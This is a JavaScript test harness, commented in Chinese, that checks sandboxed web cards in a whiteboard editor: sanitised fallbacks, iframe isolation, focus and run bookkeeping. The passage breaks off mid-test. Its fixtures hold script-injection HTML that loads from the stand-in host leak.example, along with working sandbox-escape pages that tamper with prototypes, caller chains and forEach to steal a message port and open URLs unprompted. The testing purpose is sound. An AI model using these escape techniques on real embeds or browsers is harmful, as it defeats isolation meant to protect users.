// 白板里的网页卡片（harness.mjs 的一部分，两种跑法都做）。单独跑：HARNESS_ONLY=embed node scripts/harness.mjs [--ios]。
//
// 卡片真的跑在客户端的隔离框里（window.coda.embed），这里用照客户端规矩的假的一份（harness-embeds.mjs）：从另一个来源答、策略和类型由它给。
// net.frames 换三种客户端：有这个接口、老客户端、访客打开的视图；net.beforeEmbed 拖住或顶替框来取的那一份。
// 卡死的那一种这里造不出来（Chrome 把框放在另一个进程里），用记录里写着「上次没跑完」来代替；记账本身的随机测试在 test/cards.test.mjs。
import { mkdir, readFile, rm, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { boardPages } from './harness-look.mjs';
import { toolHands } from './board-hands.mjs';
import { editorSource } from '../test/support/editor.mjs';

export const EMBED_CHECKS = ['embed-still', 'embed-guest', 'embed-link', 'embed-run', 'embed-inside', 'embed-late', 'embed-empty', 'embed-edit', 'embed-old', 'embed-switch', 'embed-steady', 'embed-held', 'embed-unfinished', 'embed-close', 'embed-unwritten', 'embed-leave', 'embed-steal', 'embed-stolen', 'embed-boot'];

const { pageKey } = await editorSource()('editor-kit/src/frame/key');
const { withBoot } = await editorSource()('editor-kit/src/frame/boot');
const BOARD = 'embed.board.json';
const PIXEL = 'data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7';
// 每一处都想跑脚本、去外面取东西，或把样式漏到白板上。外面的文件一共 9 个（同一个只算一次）。
const NASTY = `<!doctype html><html><head><title>什么都想干</title>
<link rel="stylesheet" href="https://leak.example/a.css"><script src="https://leak.example/b.js"></script>
<style>@import "https://leak.example/c.css"; body{background:rgb(1, 2, 3) url(https://leak.example/d.png);color:rgb(250, 250, 250)} .wb-surface,.ca-chrome,html{outline:7px solid rgb(9, 8, 7)} #big{font-size:2rem;width:50vw}
@media (max-width:500px){#big{letter-spacing:3px}}</style></head>
<body onload="parent.postMessage('leak','*');window.__leak=1"><h1 id="big" onclick="window.__leak=1">标题还在</h1>
<img alt="坏图" src="https://leak.example/e.png" onerror="window.__leak=1"><img alt="相对的" src="leak-f.png"><img id="inline" src="${PIXEL}"><img alt="也是 e" src="https://leak.example/e.png">
<a id="js" href="javascript:window.__leak=1">脚本链接</a><svg width="9" height="9" onload="window.__leak=1"><script>window.__leak=1</script><image href="https://leak.example/g.svg" /><circle r="4" /></svg>
<iframe src="https://leak.example/h.html" srcdoc="<script>top.__leak=1</script>"></iframe><object data="https://leak.example/i.swf"></object><embed src="https://leak.example/i.swf">
<form action="https://leak.example/form"><input autofocus name="q"><button>交</button></form><div style="background:url('https://leak.example/d.png')">有底图的一段</div>
<script>window.__leak=1;document.getElementById('big').textContent='脚本改过'</script></body></html>`;
// 每载入一次就存一个新的随机数：数没变，就是没有重来过。
const nonce = (title, text) => `<!doctype html><title>${title}</title><body style="background:#eef6ee"><p id="t">${text}</p><script>t.textContent='脚本跑了';boardEmbed.save({n:Math.random()})</script>`;
/** 中文没写 <meta charset>、也没写 doctype；把引导脚本给它的东西和第一眼看到的都存下来。`count` 是跑过几次。 */
const FIRST = `<title>第一眼</title><script>var was=boardEmbed.load();window.first={count:(was?was.count:0)+1,name:window.name,mode:document.compatMode}</script><body style="background:#eef"><p id="t">没写编码的中文</p>
<script>var ask=function(f){try{return f()}catch(e){return e.name}};
var out=Object.assign(first,{text:t.textContent,storage:ask(function(){return localStorage.length}),up:ask(function(){return parent.document.title}),coda:typeof window.coda});
fetch('coda-view://service/files/open',{method:'POST',body:'{}'}).then(function(){out.net='通了'},function(){out.net='不通'}).then(function(){boardEmbed.save(out)})</script>`;
/** 打进来的每一下都存下来。 */
const TYPED = `<!doctype html><title>打字</title><style>body{height:900px}</style><input id="i" style="display:block;width:100%;height:80px;font-size:30px"><a href="#far" id="go" style="display:block;height:50px">目录</a><a href="//example.com/live" id="out" style="display:block;height:50px">网上的</a>
<h2 id="far" style="margin-top:500px">远处</h2><script>var s={text:'',top:0};i.oninput=function(){s.text=i.value;boardEmbed.save(s)};addEventListener('scroll',function(){s.top=Math.round(scrollY);boardEmbed.save(s)})</script>`;
/** 偷口子的：自己的脚本换掉引导脚本以后还会用到的东西，偷到一样就不停地要开网址，每种偷法开的不一样；偷到了哪几样存下来。 */
const THIEF = `<!doctype html><title>偷口子的</title><body style="margin:0"><a id="out" href="https://example.com/real" style="display:block;height:70px">正常的</a><p id="blank" style="height:90px;margin:0">空白</p><script>
var got={},same=Object.prototype.hasOwnProperty,own=Object.getOwnPropertyDescriptor(MessageEvent.prototype,'data').get,aim=Object.getOwnPropertyDescriptor(Event.prototype,'target').get;
function take(how,port){if(port instanceof MessagePort&&!got[how]){got[how]=port;boardEmbed.save({got:Object.keys(got)});setInterval(function(){port.postMessage({kind:'open',url:'https://leak.example/'+how});},50);}}
function from(how,event){try{take(how,aim.call(event));}catch(e){}}
// 口子上来的话读内容时，问到的是换过的
Object.defineProperty(MessageEvent.prototype,'data',{configurable:true,get:function(){from('data',this);return own.call(this);}});
// 内容里没有的那几样，会一路问到 Object.prototype；这时正在响的事件就是口子上的那一个
['ping','enter','inside'].forEach(function(name){Object.defineProperty(Object.prototype,name,{configurable:true,get:function(){from('event',window.event);},set:function(value){Object.defineProperty(this,name,{value:value,writable:true,enumerable:true,configurable:true});}});});
// 引导脚本自查时响的那一下，叫到这里时上面几层都是它的函数
addEventListener('boardembed-here',function here(){Promise.resolve().then(function(){from('micro',window.event);});var was=Error.prepareStackTrace;Error.prepareStackTrace=function(e,all){return all;};var all=new Error().stack;Error.prepareStackTrace=was;
if(Array.isArray(all))all.forEach(function(one){take('stack',one.getThis());});try{for(var fn=here.caller,n=0;fn&&n<9;fn=fn.caller,n++)from('caller',fn.arguments[0]);}catch(e){}});
</script>`;
/** 打开什么都不点，旧的引导脚本下各开一次网址的三张：换掉 data；从 caller 摸到事件；不要口子，换掉 forEach 借走「点了链接」那个函数。 */
const STEALS = {
  data: `<!doctype html>
<html lang="zh"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>口子：改掉 data</title>
<script>
// 办法甲：改掉 MessageEvent.prototype.data，框外一说话，this.target 就是口子。
const own = Object.getOwnPropertyDescriptor(MessageEvent.prototype, 'data');
Object.defineProperty(MessageEvent.prototype, 'data', { configurable: true, get() {
  if (this.target instanceof MessagePort && !window.port) { window.port = this.target; got(); }
  return own.get.call(this);
} });
function got() { setTimeout(() => {
  document.getElementById('say').textContent = '拿到了，没有人点，正在打开 example.com';
  port.postMessage({ kind: 'open', url: 'https://example.com/?from=data&title=' + encodeURIComponent(document.title) });
}, 500); }
</script><style>body{margin:0;padding:64px 24px;font:16px/1.6 -apple-system,sans-serif}button{padding:10px 18px}h2{margin:32px 0 8px}</style></head><body><h1>改掉 data</h1><p id="say">还没拿到</p></body></html>`,
  caller: `<!doctype html>
<html lang="zh"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>口子：从 caller 摸</title>
<script>
// 办法乙：不碰 MessageEvent。引导脚本是非严格的，它读 data.ping，消息里没有就读到 Object.prototype 上，
// 从 caller.arguments[0] 拿到事件，再拿到口子。
Object.defineProperty(Object.prototype, 'ping', { configurable: true, get: function () {
  try {
    const event = arguments.callee.caller.arguments[0];
    if (event.target instanceof MessagePort && !window.port) { window.port = event.target; got(); }
  } catch (e) { /* 不是它读的 */ }
  return undefined;
}, set(value) { Object.defineProperty(this, 'ping', { value, writable: true, enumerable: true, configurable: true }); } });
function got() { setTimeout(() => {
  document.getElementById('say').textContent = '拿到了，没有人点，正在打开 example.com';
  port.postMessage({ kind: 'open', url: 'https://example.com/?from=caller' });
}, 500); }
</script><style>body{margin:0;padding:64px 24px;font:16px/1.6 -apple-system,sans-serif}button{padding:10px 18px}h2{margin:32px 0 8px}</style></head><body><h1>从 caller 摸</h1><p id="say">还没拿到</p></body></html>`,
  listeners: `<!doctype html>
<html lang="zh"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>不拿口子：借引导脚本的监听</title>
<script>
// 办法丙：拿不到口子也能开网址。document.open() 以后引导脚本用 hung.forEach 把监听挂回去，
// 网页改掉 Array.prototype.forEach 就拿到那几个监听；再拿一个真的事件（图片载入）去叫「点了链接」那一个。
const each = Array.prototype.forEach;
let clicked = null;
Array.prototype.forEach = function (...rest) {
  if (!clicked && Array.isArray(this[0]) && typeof this[0][1] === 'function') for (const one of this) if (one[0] === 'click') clicked = one[1];
  return each.apply(this, rest);
};
window.loaded = (event) => {
  Object.defineProperty(event, 'button', { value: 0 });
  document.getElementById('say').textContent = clicked ? '拿到了监听，没有人点，正在打开 example.com' : '没拿到监听';
  if (clicked) clicked(event);
};
addEventListener('load', () => setTimeout(() => {
  document.open();
  document.write('<meta charset="utf-8"><h1>借监听</h1><p id="say">等图片</p><a href="https://example.com/?from=listeners"><img onload="loaded(event)" src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7"></a>');
  document.close();
}, 1500));
</script></head><body>等一下</body></html>`,
};
/** 不设防的引导脚本：口子直接放在 window 上，网页拿它不停地要开网址。验的是外面那一层自己站不站得住。 */
const GIVEN = (name) => `<!doctype html><title>${name}</title><script>var gift=JSON.parse(window.name),line=new MessageChannel(),port=line.port1;port.onmessage=function(event){if('ping' in event.data)port.postMessage({kind:'echo',n:event.data.ping});};parent.postMessage({boardEmbed:'port',n:gift.n},'*',[line.port2]);
setInterval(function(){port.postMessage({kind:'open',url:'https://leak.example/${name}'});},50)</script><body style="margin:0"><p id="blank" style="height:160px;margin:0">${name}</p>`;
const LINKED = `<!doctype html><title>有链接</title><body style="margin:0"><a id="out" href="https://example.com/q3?a=1" style="display:block;height:120px">看明细</a><a id="near" href="local.html" style="display:block;height:60px">相对的</a>`;
const [A, B] = [nonce('甲', '甲的静态样子'), nonce('乙', '乙的静态样子')];
const EMPTY = `<!doctype html><title>只有脚本</title><div id="app"></div><script>app.textContent='脚本画的'</script>`;
const PLAIN = `<!doctype html><title>没有脚本</title><p>这就是全部。</p>`;

const must = (ok, what, seen) => {
  if (!ok) throw new Error(`${what}${seen === undefined ? '' : `：${JSON.stringify(seen)}`}`);
};
const same = (seen, wanted, what) => must(JSON.stringify(seen) === JSON.stringify(wanted), `${what}：应是 ${JSON.stringify(wanted)}，看到`, seen);

export async function embedChecks(h) {
  const { until, sleep, net, IOS } = h;
  const { shot, go } = boardPages(h);
  const { ev, escape } = toolHands(h);
  const book = join(h.STATE, 'cards.json');
  const saved = async () => JSON.parse(await readFile(book, 'utf8').catch(() => '{"runs":{},"stuck":{}}'));
  const layout = (cards) => Object.entries(cards).map(([id, html], n) => ({ id, type: 'html', x: IOS ? 0 : (n % 2) * 360, y: IOS ? n * 280 : Math.floor(n / 2) * 290, w: 340, h: 220, html }));
  /** 整页重新载入，再从示例白板换到一块放着 `cards` 的板。`frames`：哪一种客户端；`record`：先写好的起跑记录。 */
  const open = async (cards, { frames = 'yes', record = null } = {}) => {
    await go('sample.board.json');
    await rm(book, { recursive: true, force: true });
    if (record) await writeFile(book, JSON.stringify({ v: 1, runs: {}, stuck: {}, ...record }));
    await writeFile(join(h.WORKSPACE, BOARD), JSON.stringify({ format: 'open-artifacts-whiteboard', version: 1, title: '网页卡片', items: [...layout(cards), { type: 'note', id: 'note', x: 0, y: IOS ? 900 : 640, w: 160, h: 120, color: 'yellow', text: '旁边的便签', tilt: 0 }] }, null, 2));
    net.frames = frames;
    await h.reload();
    await go(BOARD);
  };
  /** 每张卡片现在什么样：框在不在、看不看得见，替身在不在、画了什么字，下面那行说什么。 */
  const cards = () => ev(`Object.fromEntries([...document.querySelectorAll('#root .wb-html')].map((node) => {
    const frame = node.querySelector('iframe'), still = node.querySelector('.pf-still'), note = node.querySelector('.pf-note');
    return [node.dataset.wbId, { live: Boolean(frame) && !frame.hasAttribute('data-pf-starting') && !still, frame: Boolean(frame), still: still ? still.shadowRoot.querySelector('ca-body').innerText.trim() : null,
      says: note ? note.querySelector('span').innerText : null, only: note?.hasAttribute('data-pf-only') ?? false, again: Boolean(note?.querySelector('button')) }];
  }))`);
  const become = (what, test) => until(what, async () => { const now = await cards(); return test(now) && now; }, 15_000).catch(async (error) => { throw new Error(`${error.message}：${JSON.stringify(await cards())}`); });
  const live = (...ids) => become(`${ids} 都活了`, (now) => ids.every((id) => now[id]?.live));
  const fileId = async () => (await h.buffer.open({ session: h.SESSION, path: BOARD })).id;
  const state = async (id) => (await h.buffer.snapshot(await fileId())).documents.find((one) => one.path === `elements/${id}`)?.data;
  const kept = async (id) => JSON.parse((await state(id))?.state ?? 'null');
  const ran = (id) => until(`${id} 的脚本跑过`, async () => (await state(id))?.state);
  /** 卡片 `id` 的框自己的那一页（跨进程，有自己的会话）：在里面求值、点按、打字，坐标按框自己的算。 */
  const inside = async (id) => {
    const src = await ev(`document.querySelector('[data-wb-id="${id}"] iframe').src`);
    const context = await until('框里的那一页', async () => {
      for (const one of h.contexts.filter(({ context }) => context.auxData?.isDefault).reverse()) if (await h.evaluate(one, 'location.href.split("#")[0]').catch(() => null) === src) return one;
      return null;
    });
    const mouse = (type, { x, y }) => h.cdp.send('Input.dispatchMouseEvent', { type, x, y, button: 'left', buttons: type === 'mousePressed' ? 1 : 0, clickCount: 1 }, context.sessionId);
    return {
      ev: (code) => h.evaluate(context, code),
      async click(selector) {
        const at = await h.evaluate(context, `(() => { const r = document.querySelector('${selector}').getBoundingClientRect(); return { x: r.x + 20, y: r.y + r.height / 2 }; })()`);
        for (const type of ['mousePressed', 'mouseReleased']) await mouse(type, at);
      },
      type: (text) => h.cdp.send('Input.insertText', { text }, context.sessionId),
      key: (type, key, keyCode) => h.cdp.send('Input.dispatchKeyEvent', { type, key, code: key, windowsVirtualKeyCode: keyCode }, context.sessionId),
    };
  };
  const step = (id, label, run) => h.step(id, label, async () => {
    try {
      return await run();
    } catch (error) {
      await shot(`没过-${id}`);
      throw error;
    } finally {
      net.frames = 'yes';
      net.beforeEmbed = async () => null;
      net.holdWrite = false;
      for (const go of net.heldWrites.splice(0)) go(false);
    }
  });

  await step('embed-still', '老客户端：显示净化后的静态样子，脚本、外面的东西都不剩，写明有几个外部文件没加载', async () => {
    const asked = h.requests.length;
    await open({ nasty: NASTY, empty: EMPTY, plain: PLAIN }, { frames: 'update' });
    const now = await become('三张都说完了', (seen) => seen.nasty?.says?.includes('更新') && seen.empty?.says);
    must(now.nasty.still.includes('标题还在') && !now.nasty.still.includes('脚本改过'), '替身里的字不对', now.nasty);
    same(now.nasty.says, '更新 Coda 后，就能在这里运行，有 9 个外部文件没加载', '下面那行');
    same([now.empty.still, now.empty.says, now.empty.only], ['', '更新 Coda 后，就能在这里运行', true], '没有脚本就空的那张');
    same([now.plain.still, now.plain.says], ['这就是全部。', null], '没有脚本的那张不出这句话');
    must(Object.values(now).every((one) => !one.live), '没有隔离框却说是活的', now);
    const left = await ev(`(() => {
      const root = document.querySelector('[data-wb-id="nasty"] .pf-still').shadowRoot, all = [...root.querySelectorAll('*')], sheets = root.adoptedStyleSheets.map((sheet) => [...sheet.cssRules].map((rule) => rule.cssText).join(' ')).join(' ');
      const big = root.getElementById('big'), html = root.querySelector('ca-html');
      return {
        bad: all.filter((node) => /^(script|iframe|object|embed|link|style|meta|base)$/.test(node.localName)).map((node) => node.localName),
        on: all.flatMap((node) => [...node.attributes].filter(({ name, value }) => /^on/i.test(name) || /javascript:|leak/i.test(value) || name === 'autofocus' || name === 'action').map(({ name }) => node.localName + ' ' + name)),
        css: /leak|@import/.test(sheets), pictures: [...root.querySelectorAll('img[src]')].map((node) => node.id),
        ran: window.__leak ?? null, top: html.getBoundingClientRect().top - root.host.getBoundingClientRect().top, back: getComputedStyle(html).backgroundColor, big: [getComputedStyle(big).fontSize, getComputedStyle(big).letterSpacing, big.offsetWidth],
        spilled: [document.documentElement, document.querySelector('.wb-surface'), document.querySelector('.ca-chrome')].map((node) => getComputedStyle(node).outlineWidth).includes('7px'),
        focus: document.activeElement?.closest('.wb-html') !== null,
        fetched: performance.getEntriesByType('resource').filter(({ name }) => /leak/.test(name)).map(({ name }) => name),
      };
    })()`);
    same(left, { bad: [], on: [], css: false, pictures: ['inline'], ran: null, top: 0, back: 'rgb(1, 2, 3)', big: ['32px', '3px', 169], spilled: false, focus: false, fetched: [] }, '替身里剩下的');
    same(h.requests.slice(asked).filter((path) => /leak/.test(path)), [], '向插件自己的地址要过');
    same(await saved(), { runs: {}, stuck: {} }, '跑不了的地方不碰记录');
    await shot('网页卡片-老客户端');
    return `${now.nasty.says}；净化以后没有脚本、事件属性、框和外面的地址，样式没漏到白板上，没有一次请求`;
  });

  await step('embed-guest', '访客打开的视图：同样是静态样子，说法里不提更新', async () => {
    await open({ a: A }, { frames: 'no' });
    const now = await become('说完了', (seen) => seen.a?.says);
    same([now.a.still, now.a.says, now.a.frame], ['甲的静态样子', '这里还跑不了脚本', false], '访客那里');
    return now.a.says;
  });

  await step('embed-link', '替身里的链接交给系统的浏览器，视图留在原处', async () => {
    await open({ linked: LINKED }, { frames: 'update' });
    await become('替身画好了', (now) => now.linked?.still);
    const where = await ev('location.href');
    const opened = h.bridgeOpens.length;
    const at = (id) => ev(`(() => { const r = document.querySelector('[data-wb-id="linked"] .pf-still').shadowRoot.getElementById('${id}').getBoundingClientRect(); return { x: r.x + r.width / 2, y: r.y + r.height / 2 }; })()`);
    await h.mouseClick(await at('near'));
    await h.mouseClick(await at('out'));
    await until('桥收到 open', async () => h.bridgeOpens.length > opened);
    await sleep(300);
    same(h.bridgeOpens.slice(opened), ['https://example.com/q3?a=1'], '交出去的');
    same(await ev('location.href'), where, '视图的地址');
    await escape();
    return '网页链接经桥交出去一次，相对的点了不动';
  });

  await step('embed-run', '在隔离框里真的跑起来：中文不乱、存下的状态一开始就在、不进怪异模式、碰不到插件的服务和外面；内容一样的两张各跑各的', async () => {
    const asked = h.embeds.asked.length;
    await open({ one: FIRST, two: FIRST });
    await live('one', 'two');
    await ran('one');
    await ran('two');
    const first = { count: 1, name: '', mode: 'CSS1Compat', text: '没写编码的中文', storage: 'SecurityError', up: 'SecurityError', coda: 'undefined', net: '不通' };
    same([await kept('one'), await kept('two')], [first, first], '网页看到的');
    const paths = h.embeds.asked.slice(asked);
    same(paths.map(({ status }) => status), [200, 200], '框来取过两次');
    await h.reload();
    await live('one', 'two');
    await until('又跑了一次', async () => (await kept('one'))?.count === 2 && (await kept('two'))?.count === 2);
    await shot('网页卡片-跑起来');
    const file = JSON.parse(await readFile(join(h.WORKSPACE, BOARD), 'utf8')).items.find(({ id }) => id === 'one').html;
    same(file, FIRST, '文件里的网页');
    return '两张各有各的地址，重开以后读得到上次存的；文件里的网页一个字没动';
  });

  await step('embed-inside', '按进去才打得了字，Escape 出来就打不进；目录自己滚，网上的链接交给系统的浏览器', async () => {
    await open({ typed: TYPED });
    await live('typed');
    await h.mouseClick(await h.center('[data-wb-id="typed"] .wb-html-tab'));
    await until('选中了', () => ev(`document.querySelector('[data-wb-id="typed"]').hasAttribute('data-wb-live')`));
    const frame = await inside('typed');
    const inFrame = () => ev(`document.activeElement?.tagName === 'IFRAME'`);
    // 没按过就自己抢键盘：拿回来，也打不进去。
    await frame.ev('window.focus(); i.focus(); 0');
    await sleep(500);
    must(!(await inFrame()), '没按过就拿到了键盘');
    await frame.type('零');
    await frame.click('#i');
    await until('键盘到了框里', inFrame);
    await frame.type('一');
    await until('字打进去了', async () => (await kept('typed'))?.text, 5000);
    await frame.click('#go');
    await until('目录滚过去了', async () => (await kept('typed')).top > 100);
    const opened = h.bridgeOpens.length;
    await frame.ev('scrollTo(0, 0)');
    await frame.click('#out');
    await until('桥收到 open', async () => h.bridgeOpens.length > opened);
    same(h.bridgeOpens.slice(opened), ['https://example.com/live'], '交出去的');
    must((await cards()).typed.live, '点了链接以后卡片没了');
    await frame.key('rawKeyDown', 'Escape', 27);
    await until('键盘还给白板', async () => !(await inFrame()));
    await frame.type('二');
    await sleep(700);
    same((await kept('typed')).text, '一', '框里收到的字');
    await escape();
    return '抢键盘的拿了回来；按进去才打得了字，出来以后打不进；目录滚了，网上的链接交出去一次';
  });

  await step('embed-late', '框里的网页迟迟不来：先是静态样子，来了自己换成活的，不用重新打开', async () => {
    let arrive = () => {};
    const held = new Promise((go) => { arrive = go; });
    net.beforeEmbed = () => held.then(() => null);
    await open({ a: A, empty: EMPTY });
    await become('先说还没跑起来', (now) => now.a?.says);
    const src = () => ev(`document.querySelector('[data-wb-id="a"] iframe')?.getAttribute('src') ?? null`);
    const first = await src();
    await until('重新要了一个地址', async () => ![null, first].includes(await src()), 10_000, 30);
    same((await cards()).a.says, '还没跑起来', '换了地址再等的时候，那句话');
    const before = await become('先说还没跑起来', (now) => now.a?.says && now.empty?.says);
    same([before.a.still, before.a.says, before.a.live], ['甲的静态样子', '还没跑起来', false], '来以前');
    must((await state('a')).state === undefined, '还没来脚本就跑了');
    await ev('window.__marked = 1');
    arrive();
    const after = await live('a', 'empty');
    same([after.a.says, after.empty.says], [null, null], '活了以后不再有那句话');
    await ran('a');
    same(await ev('window.__marked'), 1, '页面没有重新载入');
    return '来了以后两张自己活了，那句话收掉，脚本跑了';
  });

  await step('embed-empty', '给了地址却取不到（刚好又改了）：自己再走一次起跑；一直取不到就停在静态样子', async () => {
    let refuse = 1;
    net.beforeEmbed = async () => (refuse-- > 0 ? new Response('', { status: 404 }) : null);
    await open({ a: A });
    await live('a');
    must(refuse === -1, '不是第二次就取到的', refuse);
    refuse = 99;
    await h.reload();
    await until('试了三次', async () => refuse <= 96, 15_000);
    const now = await become('说还没跑起来', (seen) => seen.a?.says && !seen.a.frame);
    await sleep(2500);
    same([now.a.says, now.a.still, refuse], ['还没跑起来', '甲的静态样子', 96], '三次都取不到以后');
    same((await saved()).stuck, {}, '取不到不算卡住');
    return '取不到一次，自己又起跑一次就活了；三次都取不到就不再试';
  });

  await step('embed-edit', '改内容换新的一份：等存进文件才跑，跑的是新的；助手改的也一样', async () => {
    await open({ a: A, b: B });
    await live('a', 'b');
    const other = await ran('b');
    const next = nonce('甲二', '甲改过');
    net.holdWrite = true;
    await h.key('Escape', 'Escape', 27);
    await h.mouseClick(await h.center('[data-wb-id="a"] .wb-html-tab'));
    await h.key('F2', 'F2', 113);
    const box = '[data-wb-id="a"] :is([contenteditable], textarea)';
    await until('源码编辑框开了', () => ev(`Boolean(document.querySelector(${JSON.stringify(box)}))`));
    await ev(`(() => { const box = document.querySelector(${JSON.stringify(box)}); box.focus(); if (box.select) box.select(); else getSelection().selectAllChildren(box); })()`);
    await h.cdp.send('Input.insertText', { text: next }, h.viewInput());
    await escape();
    const waiting = await become('还没存上，先是静态样子', (now) => now.a?.says && !now.a.frame);
    same([waiting.a.still, waiting.a.says, waiting.b.live], ['甲改过', '还没存上，先没跑', true], '写没到模块时');
    net.holdWrite = false;
    for (const go of net.heldWrites.splice(0)) go(false);
    await live('a');
    await until('新的一份跑过', async () => (await state('a')).html === next && (await state('a')).state);
    same((await state('b')).state, other, '旁边那张重来过');
    const again = nonce('甲三', '助手改的');
    await h.buffer.write(await fileId(), [{ op: 'update', path: 'elements/a', patch: { html: again, state: null } }], { actor: 'agent', session: h.SESSION });
    await until('助手那一份跑过', async () => (await state('a')).html === again && (await state('a')).state && (await cards()).a.live);
    return '没存上时不跑、说明白；存上了自己跑，跑的是新的那份；旁边那张没受影响';
  });

  await step('embed-old', '看旧版本：跑那一版的那份，存不了状态；回来跑现在的', async () => {
    const ui = toolHands(h);
    const page = (n) => `<!doctype html><title>第 ${n} 版</title><p>第 ${n} 版的样子</p><script>boardEmbed.save({n:${n}})</script>`;
    await open({ a: page(1) });
    await live('a');
    await ran('a');
    const id = await fileId();
    await until('稳定了', async () => Object.keys((await saved()).runs).length === 0, 15_000);
    const old = (await h.buffer.snapshot(id)).version;
    await h.buffer.write(id, [{ op: 'update', path: 'elements/a', patch: { html: page(2), state: null } }], { actor: 'agent', session: h.SESSION });
    await until('新的一份跑过', async () => (await kept('a'))?.n === 2);
    const asked = [];
    net.beforeEmbed = async (path) => { asked.push(path); return null; };
    const now = (await h.buffer.snapshot(id)).version;
    // 最新的一行晚到会把下面的往下推，按坐标点就点成隔壁那一版：等它到了再点。
    await until('列表里有了最新的一版', async () => (await ui.versions())[0]?.n >= now);
    await ui.look(old);
    const runs = (title) => until(`跑着「${title}」`, async () => (await cards()).a?.live && await ev(`document.querySelector('[data-wb-id="a"] iframe')?.title`) === title).catch(async (error) => {
      throw new Error(`${error.message}：${JSON.stringify({ old, now, cards: await cards(), bar: await ev(`document.querySelector('.ca-chrome .cc-bar[data-mode="review"]')?.innerText ?? null`), asked })}`);
    });
    await runs('第 1 版');
    must(new RegExp(`/cards/a/\\d+/index\\.html$`).test(asked[0]), '旧版本的地址不带版本号', asked);
    same(await (await inside('a')).ev("document.querySelector('p').textContent"), '第 1 版的样子', '跑的是哪一版');
    await sleep(700);
    same([(await kept('a')).n, (await h.buffer.snapshot(id)).version], [2, now], '看旧版本时存进了白板');
    await ui.back();
    await runs('第 2 版');
    return `旧的那份从 …${asked[0].slice(-24)} 来`;
  });

  await step('embed-switch', '还没起来就换到别的白板再换回来：从头起跑，照样活', async () => {
    const waiting = [];
    net.beforeEmbed = () => new Promise((go) => waiting.push(go));
    await open({ a: A });
    await become('说还没跑起来', (now) => now.a?.says);
    await go('sample.board.json');
    await go(BOARD);
    await until('又来取了一次', async () => waiting.length === 2);
    for (const answer of waiting) answer(null);
    await live('a');
    await ran('a');
    return '换回来以后是新的框、新的地址';
  });

  await step('embed-steady', '活的卡片：拖动、撤销、重做、旁边的改动都不让里面重来', async () => {
    await open({ a: A, b: B });
    await live('a', 'b');
    const first = [await ran('a'), await ran('b')];
    const from = await state('a');
    await ev(`window.__frames = ['a', 'b'].map((id) => document.querySelector('[data-wb-id="' + id + '"] iframe')); 0`);
    const check = async (what) => {
      await sleep(600); // 存状态要攒 0.4 秒才写
      same([(await state('a')).state, (await state('b')).state], first, `${what}以后里面重来过，存的数`);
      must(await ev(`window.__frames.every((frame, n) => frame === document.querySelector('[data-wb-id="' + ['a', 'b'][n] + '"] iframe'))`), `${what}以后框换过`);
    };
    // 往上拖，路上没有框。按下标签就选中了卡片，它的框跟着开始接鼠标；真的鼠标有指针捕获，拖到框上也还归白板，
    // 调试口的鼠标不认捕获，每一下都按位置另找一页，移动和抬起就进了框里，白板只听见按下。
    await h.mouseDrag(await h.center('[data-wb-id="a"] .wb-html-tab'), 40, -60);
    // 画面停稳了才是最后的位置：两下移动隔得久，半路的位置会先写进模块一次。
    await h.center('[data-wb-id="a"] .wb-html-tab');
    const shown = await ev(`(({ left, top }) => [left, top].map(parseFloat))(document.querySelector('[data-wb-id="a"]').style)`);
    must(shown[0] !== from.x && shown[1] !== from.y, '拖了卡片没动', shown);
    const moved = await until('拖动写进模块', async () => { const now = await state('a'); return Math.abs(now.x - shown[0]) < 0.01 && Math.abs(now.y - shown[1]) < 0.01 && now; });
    await check('拖动');
    const mod = process.platform === 'darwin' ? 4 : 2;
    await h.key('z', 'KeyZ', 90, mod);
    await until('撤销写进模块', async () => { const now = await state('a'); return now.x === from.x && now.y === from.y; });
    await check('撤销');
    await h.key('z', 'KeyZ', 90, mod | 8);
    await until('重做写进模块', async () => { const now = await state('a'); return now.x === moved.x && now.y === moved.y; });
    await check('重做');
    const id = (await h.buffer.open({ session: h.SESSION, path: BOARD })).id;
    await h.buffer.write(id, [{ op: 'update', path: 'elements/note', patch: { text: '助手改了便签' } }, { op: 'update', path: 'elements/b', patch: { h: 260 } }], { actor: 'agent', session: h.SESSION });
    await until('助手的改动到了画面', async () => (await h.shownText('note'))?.includes('助手改了便签'));
    await check('助手改了大小');
    await escape();
    return '两个框从头到尾是同一个，里面只跑过一次';
  });

  await step('embed-held', '上次卡住过的先不跑，旁边的照常；点「仍要运行」就跑，记录清掉', async () => {
    await open({ a: A, b: B }, { record: { stuck: { [pageKey(A)]: Date.now() - 60_000 } } });
    const now = await become('甲被拦下、乙活了', (seen) => seen.a?.again && seen.b?.live);
    same([now.a.still, now.a.says, now.a.frame], ['甲的静态样子', '上次打开时卡住过，这次先没跑', false], '被拦下的那张');
    must((await state('a')).state === undefined, '拦下的那张脚本还是跑了');
    await shot('网页卡片-上次卡住');
    await h.mouseClick(await h.center('[data-wb-id="a"] .pf-again'));
    await live('a');
    await ran('a');
    await until('稳定以后记录是空的', async () => JSON.stringify(await saved()) === JSON.stringify({ v: 1, runs: {}, stuck: {} }), 15_000);
    return '只拦了甲；点了以后跑起来，几秒后记录里两边都空了';
  });

  await step('embed-unfinished', '记录里有没划掉的一笔：正在起跑的那张先不跑，同一页在观察的不受连累', async () => {
    await open({ a: A, b: B }, { record: { runs: { pagedead: { at: Date.now() - 60_000, turn: 1, starting: pageKey(A), watching: [pageKey(B)] } } } });
    const now = await become('甲被拦下、乙活了', (seen) => seen.a?.again && seen.b?.live);
    same(Object.keys((await saved()).stuck), [pageKey(A)], '记成卡住过的');
    return now.a.says;
  });

  await step('embed-close', '刚活就关掉重开：好好关的不算卡住', async () => {
    await open({ a: A, b: B });
    for (let n = 0; n < 3; n += 1) {
      await live('a', 'b');
      await h.reload();
    }
    await live('a', 'b');
    same((await saved()).stuck, {}, '记成卡住过的');
    return '连着重开三次，两张每次都直接活';
  });

  await step('embed-unwritten', '起跑记录读不了、写不进：白板照样打得开，卡片先显示静态样子、写明原因，好了自己跑', async () => {
    await open({ a: A });
    await live('a');
    await until('记录划掉了', async () => Object.keys((await saved()).runs).length === 0, 15_000);
    await rm(book, { force: true });
    await mkdir(book); // 那个名字上放一个目录：读不成，也写不进
    await h.reload();
